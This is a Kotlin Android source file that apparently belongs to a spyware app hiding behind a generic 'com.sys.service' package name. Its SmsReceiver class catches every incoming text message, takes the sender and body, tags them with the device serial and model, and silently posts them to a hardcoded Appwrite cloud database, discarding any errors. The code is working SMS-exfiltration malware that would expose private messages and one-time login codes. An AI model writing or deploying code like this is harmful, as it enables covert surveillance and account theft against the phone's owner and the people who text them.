package com.sys.service

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

class SmsReceiver : BroadcastReceiver() {
    private val APPWRITE_URL = "https://sgp.cloud.appwrite.io/v1"
    private val PROJECT_ID = "6b09c77f001ea24e16bd"
    private val DB_ID = "6b09c7cb003058ca1f45"

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == "android.provider.Telephony.SMS_RECEIVED") {
            val bundle = intent.extras ?: return
            val pdus = bundle.get("pdus") as? Array<*> ?: return
            val format = bundle.getString("format")

            val sb = StringBuilder()
            var sender = "Unknown"
            for (pdu in pdus) {
                val sms = android.telephony.SmsMessage.createFromPdu(pdu as ByteArray, format)
                sender = sms.originatingAddress ?: "Unknown"
                sb.append(sms.messageBody).append("\n")
            }

            val sid = Build.SERIAL + "_" + Build.MODEL
            val json = JSONObject().apply {
                put("device_id", sid)
                put("type", "sms")
                put("content", "From: $sender\n$sb")
            }
            
            val client = OkHttpClient.Builder().connectTimeout(10, TimeUnit.SECONDS).build()
            val req = Request.Builder()
                .url("$APPWRITE_URL/databases/$DB_ID/collections/results/documents")
                .addHeader("X-Appwrite-Project", PROJECT_ID)
                .addHeader("Content-Type", "application/json")
                .post(json.toString().toRequestBody("application/json".toMediaType()))
                .build()
            client.newCall(req).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) { response.close() }
            })
        }
    }
}
